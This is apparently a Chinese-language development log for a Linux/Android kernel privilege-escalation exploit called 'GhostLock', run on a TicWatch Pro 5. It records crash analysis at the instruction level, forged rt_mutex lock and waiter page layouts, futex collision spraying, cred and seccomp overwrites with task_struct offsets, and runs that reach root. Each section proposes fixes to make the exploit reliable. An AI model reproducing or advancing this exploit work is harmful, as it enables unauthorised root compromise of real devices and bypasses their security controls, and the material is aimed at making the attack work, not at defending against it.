# round111 — 崩点对象钉到指令级；两条"绕开 W3"的路被否定；上游路由实现对照

**时间**：2026-10-03 17:35–18:0x
**设备**：TicWatch Pro 5（dace）`5.15.144-android13-8-gc8ae98590581-ab151`
**二进制**：gl174（run10/run11）+ 新探针 gl175
**结论一句话**：崩点是**我们伪造的那把锁**（`x27 = page+0xe80 = LOCK_OFF`）的
`waiters.rb_leftmost` 里出现了**用户态地址**；两条"不用 W3 的用户态出路"都被实测否定；
上游路由实现证实 `GHOSTLOCK_MCAST_STAMP=upstream` 才是忠实配置，而 port 默认往 stamp 里
多写了一个 triple（上游特意留零的 24 字节）。

---

## 1. 崩点对象：x27 **就是**我们的伪造锁（不是 waiter、不是 stamp）

`/sys/fs/pstore/dmesg-ramoops-0` 的 `Code:` 行在 run7/8/9/10/11 **完全一致**：

```
Code: 54007440 36000114 f9400b60 b40005c0 (f9401c08)
```

用 round76 的 `find_walk.py`（模式 `4074005414010036600b40f9c00500b4081c40f9`）命中
**`Image+0x1737b74`**。配合 `walk_window.asm` 的完整上下文：

```
1737b4c:  cmp  x27, x13
1737b54:  add  x8, x27, #0x18        ; lock->owner
1737b58:  ldar x8, [x8]
1737b5c:  and  x8, x8, #~1
1737b60:  cmp  x8, x5                ; owner == task ?
1737b68:  tbz  w20, #0x0, 0x1737b88
1737b6c:  ldr  x0, [x27, #0x10]      ; ★ x0 = lock->waiters.rb_leftmost   ← x27 是【锁】
1737b70:  cbz  x0, 0x1737c28        ; ★ 生存条件：这一个 qword == 0
1737b74:  ldr  x8, [x0, #0x38]       ; ★ 崩在这：x8 = waiter->lock
1737b7c:  cmp  x8, x27               ; 一致性检查 waiter->lock == lock
1737b80:  b.eq 0x1737c2c
```

**`rc == 0` 的两个关键寄存器事实**（五次运行都成立）：

| run | `x27` | `x27 - 0xe80` | 说明 |
|---|---|---|---|
| run8 | `ffffff806c720e80` | `…6c720000` | 4 KB 对齐 ✓ |
| run10 | `ffffff806ca34e80` | `…6ca34000` | 4 KB 对齐 ✓ |
| run11 | `ffffff802d36ce80` | `…2d36c000` | 4 KB 对齐 ✓ |

`x27` 的低 16 位恒为 **`ce80`**，而 `target.h` 里 **`LOCK_OFF = 0x0E80`**、
`W0_OFF = 0x1180`、`LOCK2_OFF = 0x2800`。而日志里每把锁都打印成
`lock=ffffff80xxxxce80`（= `page + 0xe80`）。

⇒ **x27 = 本 stage 页里的 LOCK_OFF 那把锁**（不是 `LOCK2_OFF`，也不是 waiter/task）。这条
把 round76/round109 的"生存条件 `*(x27+0x10)==0`"翻译成一句可执行的话：

> **我们要保证 `page[LOCK_OFF + 0x10]`（= `waiters.rb_leftmost`）在被 walk 读到的那一刻，
> 要么等于我们的 waiter（一个内核页地址），要么等于 0。它现在两者都不是。**

而 `util.c` 的页构造**明明写了对的值**：

```c
put32(p, S_LOCK + 0x00, 0);         /* wait_lock  */
put64(p, S_LOCK + 0x08, S_W0P);     /* waiters.rb_node     = waiter */
put64(p, S_LOCK + 0x10, S_W0P);     /* waiters.rb_leftmost = waiter  ← 本应在这里 */
put64(p, S_LOCK + 0x18, S_TASKP);   /* owner = 真实 task */
```

⇒ **这个 qword 在 walk 时已经不是我们写的值了。** 结合 `rb_erase_cached()` 的语义：

```c
if (root->rb_leftmost == node) root->rb_leftmost = rb_next(node);   /* 第一次 walk 会改它 */
```

以及 port 自己写在 `util.c` 页构造上方的注释：

> *"A single walk is destructive here: rt_mutex_dequeue/enqueue rewrite
> &lock->waiters.rb_node and rb_leftmost, and the erase consumes the entry, so a
> **second pass over the same lock** trips `rt_mutex_top_waiter()` BUG_ON
> (observed: rtmutex_common.h:118, Comm: gl87)."*

⇒ **本 stage 的那把锁在"本 stage 的 walk"到达之前，就已经被走过一次（或被写入过别的值）。**

### 1.1 关键时序证据：**碰撞搜索发生在页布局写入之前**

run10/run11 崩在**第三个 stage（W2 real_cred）的 spray 内部**，日志最后一行是
`[spray] futex collisions found +2915ms`，**紧接的下一句本该是 `mm_struct leaked=`**。
而一次 spray 的完整时序（run11 W1 块）是：

```
[T+239ms]   heap spray start
[spray] mm spray + kernelsnitch ready      +368ms
[spray] finding futex collisions...        +876ms
[spray] early collision screen 11/3 at 37%
[spray] futex collisions found             +2126ms      ← 到这里为止，页布局【还没写】
[spray] mm_struct leaked=…                 +2143ms
[spray] leaked=… slab_base=… frag_order=2
[-] slot1 owner == slot0 owner (…); walk 2 will follow a stale PI link
[*] payload waiter@…  compact=1 child=1 …              ← 【页布局在这里才写入】
[*]   tree_entry = {pc=1 right=0 left=0} -> 0x...860 *(root)=0
[*]   pi_tree    = {…}
[*]   store bytes: …
[spray] reclaim: pairs=48 used=48 …
[spray] payload ready                      +2292ms
```

**⇒ 碰撞搜索（正是驱动 `rt_mutex_adjust_prio_chain` 的那一步）跑在 `build_frag_page()`
把 `LOCK_OFF`/`W0_OFF` 写进去之前。** 那一刻 `page[LOCK_OFF+0x10]` 里是**被回收页的残留**，
而残留里恰好出现用户态地址是很容易的（内核里到处都是用户指针，例如 futex 的 `uaddr`）。

**这就是 `x0 = 0x0000007fd8b71f87`（用户栈地址，bit0=1 像 `__rb_parent_color`）的由来。**
x27 是内核页地址、读出的却是用户地址 —— 只有"页内容是别人的残留"能解释。

**W1 与 W2-cred 之所以能过**：它们的碰撞搜索**没有命中**我们的锁（概率性；
`early collision screen 11/3 / 9/3 / 15/3` 每次都不同）——**不是因为这个顺序是安全的，只是那次没踩到**。

### 1.2 由此得到的具体修法（下一轮，payload 侧，小改动）

在**任何能触发 PI walk 的动作之前**，先把页里最危险的那两个 qword 置零/置成安全值：

1. 在页被 spray 到手、发出任何 `futex` 系统调用**之前**，写
   `page[LOCK_OFF+0x08] = 0`、`page[LOCK_OFF+0x10] = 0`、`page[LOCK2_OFF+0x08/0x10] = 0`；
   `rb_leftmost == 0` 时 walk 走 `cbz x0, →0x1737c28` **安全跳走**（不写、不崩）。
2. 或者把 `build_frag_page()` 的锁/waiter 部分**提到碰撞搜索之前**（只要能拿到
   `fake_task/task_group`；拿不到就先写 1 与 0 的占位）。
3. 这属于"**把必崩分支变成安全失败**"那一类改法，与 round106 §6.3 的方向一致。

---

## 2. 两条"不用 W3"的用户态出路 —— **都被实测否定**

### 2.1 权威资料：filter **跨 execve 保留**（不是被丢弃）

man7/Kerrisk 的 seccomp 讲义与内核文档：*"Filters are inherited across fork(), clone(),
and **execve()**"*。`no_new_privs` 的作用是**阻止 setuid/file-capability 提权**，
**不是**让 filter 在特权 exec 时被丢弃。⇒ "exec 一个带 file cap 的文件甩掉 filter"
**不成立**。这也与实测一致（`F /libc: Fatal signal 31 (SIGSYS) … in tid 5390 (sh)`）。

### 2.2 实测：**blocked / ignored SIGSYS 也不救**

新加探针 **`--sigsysexec`**（`main.c`，零内核写入、不需点火；app 侧
`--es mode sigsysexec --ez autorun true`）。它做三件事：

1. `sigprocmask(SIG_BLOCK, {SIGSYS})` + `SIG_IGN`，然后在**进程内**打 setregid/setgroups/setresuid；
2. **决定性的**：`fork()` + `execve("/proc/self/exe", "--gidprobe")` —— execve 会重置
   *disposition* 但**保留 mask**，所以这是"信号掩码能否救 exec 出来的镜像"的判据；
3. 真实目标：`execve("/system/bin/sh", "-c", "echo SH-SURVIVED-VIA-EXEC; id; setgroups 0")`。

**shell 域对照**（无 app filter）：探针完全正常，`fresh --gidprobe status=0 exit=0`、
`SH-SURVIVED-VIA-EXEC`、`/system/bin/sh status=0 exit=0`。

**app 域（uid 10089，`Seccomp=2`）**：

```
[*] === sigsysexec probe (no kernel writes) uid=10089 ===
[*] sigprocmask(SIG_BLOCK,SIGSYS) rc=0 blocked=1; SIG_IGN installed
   ← 到此为止；随后
GhostLock: runner exited rc=-2031 (raw status 31)      ← raw 31 = 被 SIGSYS 杀死
```

⇒ **blocked + ignored 的 SIGSYS 仍然杀进程。** 进程在 `_exit` 之前连一行都写不出来。

### 2.3 结论

**W3（内核侧清 `TIF_SECCOMP` + `seccomp.mode`）是唯一出路，不能省。**
（复核 round107 的结论：W3 不能删，它就是"把 root 交给 Magisk"的那一跳 —— 因为
`seccomp` 跨 `fork()` 继承、跨 `execve()` 保留，而 `magisk`/`magiskpolicy`/`busybox`
必然是 exec 出来的独立二进制。）

---

## 3. 上游路由实现（首次通读 `route/multicast_waiter_route.cpp`）

**上游的 stamp 只写三个位置**（`payload_builder.cpp:49-54`）：

```cpp
bool encode_multicast_waiter(buffer, waiter_offset, task_offset, lock_offset,
                            fake_task, fake_lock) {
    return span_store64(buffer, waiter_offset + task_offset, fake_task) &&
           span_store64(buffer, waiter_offset + lock_offset, fake_lock);
}
```

然后 `multicast_waiter_route.cpp`：

```cpp
memcpy(stamp + 8, &family /*AF_UNSPEC*/, sizeof(family));
```

**⇒ 上游的 stamp = 全零 + `[8]=AF_UNSPEC` + `[0x90]=fake_task` + `[0x98]=fake_lock`。**
**节点三元组完全不在 stamp 里**（`waiter+0x00/0x08/0x10` 与 `+0x10..0x2f` 都保持 0）。

这**证实**了 port 里 `GHOSTLOCK_MCAST_STAMP=upstream` 那个分支才是忠实上游配置，
而 **port 默认（`MCAST_STAMP=port`）往 stamp 的 `off+0x00/+0x08` 多写了一个 triple**
—— port 自己的注释就说它 *"only works by accident when the conditional branch of
`__rb_change_child()` happens to pick the target"*。

**上游还多两个 port 缺失的机制**（`multicast_waiter_route.cpp:127-157`）：

1. **`MulticastPolicy::w2_fast_repair_prebuild/activate`** —— 一个 **`WriteMode::Zero`**
   的独立 stage，写 `data_alias(init_cred_image_addr()) + 8`，日志 `W2b: firing prebuilt
   init_cred+8 repair`。**这是"写 0"的第二次使用**（第一次是 W3），而 port 里没有。
2. **页面的 `prepare_good_kernel_page` → `stash_prebuilt_page` → `activate_prebuilt_page`**
   —— 上游**预建**页面、**推迟激活**，而不是每个 stage 现 spray 一次。

上游的 `ROUTE_OK` 判据也不同：`stamp_result == 0 || consumer_success > 0`
（port 要求 `calls==1 && success==1`）。

---

## 4. 本轮点火记录（都安全收尾）

| run | 配置 | 结果 |
|---|---|---|
| run10 | `GHOSTLOCK_MCAST_STAMP=upstream` | panic `+0x4b8`，崩在 **W2-real_cred 的 spray 内** |
| run11 | `GHOSTLOCK_W1_UPSTREAM_SHAPE=0` | panic `+0x4b8`，**同一位置**；日志确认 `[perongh shape]` **已生效** |

两次都：`bootreason=kernel_panic,oops:_fatal_exception` → 自重启；
收尾 `enforce=1 checkreqprot=0 payload=0 magiskd=0`，**无循环**（armed 在 boot #1 被消费）。

`GHOSTLOCK_W1_UPSTREAM_SHAPE=0` **不解决问题**（`util.c` 里那段"这就是 dace 上的 panic"
的注释指的是另一条路径 —— 它防的是 `task->pi_waiters` 被 `rb_first()` 走出映射，
不是本轮的 `lock->waiters.rb_leftmost` 残留）。

**副产品**：新探针 `--sigsysexec` 已并入 gl175（2,376,352 B，`GHOSTLOCK_INIT_PARITY` ×1），
`--dry-run`/`--gidprobe` 回归正常。**gl175 的默认行为与 gl174 完全一致**，只是多了一个
不参与流程的诊断档。

---

## 5. 下一步（按性价比排序）

1. **（1.2 的修法）** 让锁/waiter 的 `rb_leftmost` 在**任何 futex 动作之前**就是安全的
   （先写 0）。这是本轮唯一的**功能性**修法，改动小、判据清楚（`cbz` 安全跳走）。
2. 把 `GHOSTLOCK_MCAST_STAMP=upstream` 作为**默认**（忠实上游），而不是可选项
   —— port 默认那个 triple 是自作主张。
3. 评估移植上游的 **`w2_fast_repair`（`WriteMode::Zero` 写 `init_cred+8`）** 与
   **页面 prebuild/stash/activate**：它们可能正是"上游不崩"的结构性原因（每 stage 现 spray
   会让页面在**未初始化**状态下暴露给碰撞搜索，见 §1.1）。
4. 只有在 1–3 之后，才谈"95% 基准采样"与"无 adb 的幽灵进程闸门"。

## 6. 设备收尾

`enforce=1`、`checkreqprot=0`、`payload=0`、`magiskd=0`、无 root payload 残留。
日志：`work/run10-20261003/`、`work/run11-20261003/`。
---

## 7. 追记（18:00–18:15）：run12/run13 —— **走通到 W3**，并定位两个真 bug + 一条根因假设

### 7.1 run12（gl174 + `W2_SECOND=realcred`）—— app 域**走得最远的一次**

```
=== W2: cred === target=0xffffff8047f50798 mode=2 leaf=0   -> mcast route won
second write target=0xffffff8047f50790 mode=2 (same page, no respray) -> mcast route won
[GLROOT] payload: doors open                    <- ★★ 子进程拿到 root 并发布了门
=== W3: TIF_SECCOMP === leaf=1                  -> mcast route won   ★
=== W3: seccomp mode === leaf=1                 -> mcast route won   ★
W3: TIF_SECCOMP+mode attempt 2/6                <- 验证没过 → 重试 → 重试时 panic(+0xfa8)
```

⇒ **`GHOSTLOCK_W2_SECOND=realcred`（= 上游 `stash/activate_prebuilt_page` 的等价物，
`select_route_slot(1)`）在 gl174 之后可用**，且 **W3 的两次写都路由成功**。
旧注释里"确定性失败（calls=0，6/6）"是 gl174 修 owner 池**之前**的测量。

### 7.2 `GHOSTLOCK_W2_SECOND` 是**全局**的 —— 修掉（gl176）

`do_one_write()` 在 `main.c`，而该 env 的判断没有作用域 ⇒ **W3 也被额外写了一次**：

```
=== W3: TIF_SECCOMP === leaf=1 -> route won
second write target=…790 mode=1 (same page, no respray)   <- ★ leaf 写 0 到 child_task+real_cred
```

**把子进程的 `real_cred` 清零** ⇒ W3 验证必失败。修法：新增 `g_w2_second_scope`，
只在 `retry_write_stage("W2: cred", …)` 前后置位。**run13 实测已无该多余写。**

### 7.3 W3 重试不重建 owner 池 —— 修掉（gl176）

`for (attempt = 1; attempt <= 6; attempt++)` 里只有 `attempt == 1` 调了 `slab_drain()`；
每次重试会 spray **新页**但沿用一个**已被 walk 过**的 owner（`g_walk_seq` 不复位）
⇒ 必踩 `rt_mutex_adjust_prio_chain+0xfa8`。run12 的 panic 就是它
（`x9/x11 = 0x253a0000573f6000`，形如被截掉 tag nibble 的 mm_struct）。
修法：`attempt > 1` 时先 `gl_build_owner_pool()`。

### 7.4 run13（gl176）实测：子进程 `_exit(3)` —— **W2 第二发没真的写进去**

```
W2: cred -> won ；second write … mode=2 (same page) -> won
W3: TIF_SECCOMP -> won ；W3: seccomp mode -> won
[-] W3 lost the child (status=0x300)      <- ★ 0x300 = exit code 3
```

`_exit(3)` 的语义（`main.c:2424-2443`）：**"cred pair never closed"** —— 子进程等满
`GHOSTLOCK_PAIR_WAIT`（默认 450 tick = 45 s）后 `getuid() != real_cred->uid` 仍未合上，
于是**拒绝 commit 凭据**（否则会 BUG `kernel/cred.c:459`）并自杀。
⇒ **同页第二发"路由成功"≠"写进去了"**。run12 合上了、run13 没合上 ⇒ **概率性。**

两条第二发机制互补地失败：

| 机制 | 失败方式 |
|---|---|
| 同页 slot-1（`W2_SECOND=realcred`） | 路由 ok，但**存储时有时不落地**（run13） |
| 独立新阶段（`W2_SECOND_FRESH=1`，默认） | 有 15 次重试，但它的 **spray 会崩**（run10/11） |

### 7.5 ★ 根因假设（本轮最锐利的一条）：**只初始化了一页，却持有上千页**

`[spray] reclaim: pairs=48 used=48 queued_frag_pages=1248 … pool(held=1040 seed=0 rel_pairs=40)`
⇒ 一次 spray 扣住 **~1040–1248 个 frag 页**，而 `build_frag_page()` **只把锁/waiter/task
布局写进被 reclaim 的那一页**。kernelsnitch 的碰撞搜索让 futex 的 `rt_mutex` 落进**任意**一页 ——
落在**未初始化**的页里时，`lock->waiters.rb_leftmost`（`+0x10`）是回收残渣
（内核里到处都是用户指针，例如 futex 的 `uaddr`），于是：

```
1737b6c  ldr x0, [x27, #0x10]   ; x0 = 残渣（用户态地址 0x7f…）
1737b70  cbz x0, ->安全 BAIL     ; ★ 只有这一个 qword 为 0 才安全
1737b74  ldr x8, [x0, #0x38]    ; ★ 崩
```

**这同时解释**：① 崩点是概率性的（哪一页被 futex 选中）；② `x27 = page+0xe80` 却"内容不是我们的"；
③ 为什么 W1/W2-cred 常能过（那次没踩到）。

**修法（下一轮，payload 侧）**：spray 拿到页面后，**对每一页**把
`LOCK_OFF+0x08/0x10` 与 `LOCK2_OFF+0x08/0x10` 写成 0（`rb_leftmost == 0` ⇒ 任何意外 walk
都走 `cbz` 安全跳走），**只有**真正要用的那一页再写完整布局。
判据：panic 从"确定性复现"变成"不再出现（或变成可重试失败）"。

### 7.6 偏移核对（顺带，**量级值得复核**）

同一个 `TASK_SECCOMP_OFF` 有四个不同值：

| 来源 | `TASK_CRED_OFF` | `TASK_REAL_CRED_OFF` | `TASK_SECCOMP_OFF` |
|---|---|---|---|
| `target.h` | 0x820 | 0x818 | 0x8E8 |
| `runtime_struct_offsets.h`（fallback） | 0x900 | 0x8F8 | 0x9C8 |
| `kernels/offsets.h` 三个机型条目 | — | — | 0x900 / 0x9C8 / 0x8E8 |
| **运行时实测（run12/13 日志反推）** | **0x798** | **0x790** | **0x860** |

`TASK_CRED_OFF = 0x798` **被证明是对的**（两次真拿到 root ⇒ `getuid()` 从 `cred` 读出 0）。
`TASK_SECCOMP_OFF = 0x860` 与前三者都不同，**尚未独立验证** —— 若它是错的，W3 的 `mode` 写
就会把 0 写进 `task_struct` 的别的字段。建议下一步用同一套"运行时实测"方法钉住它
（例如先只写 `thread_info.flags`，再看 `TIF_SECCOMP` 之外的位能否保留）。

### 7.7 由此确定的下一步优先级

1. **让 W2 的第二发可靠落地**（当前唯一挡住 root 的环节）。两条候选：
   a. 修 §7.5 的"上千页未初始化"⇒ `W2_SECOND_FRESH=1`（自带 15 次重试）就能用；
   b. 给同页第二发加**闭环重试**（以 `getuid()==real_cred->uid` 为判据）。
2. 验证 `TASK_SECCOMP_OFF = 0x860`（§7.6）。
3. 把 `GHOSTLOCK_MCAST_STAMP=upstream` 变默认（忠实上游，§3）。
4. 评估移植上游的 `w2_fast_repair` 与页面 prebuild/stash/activate。
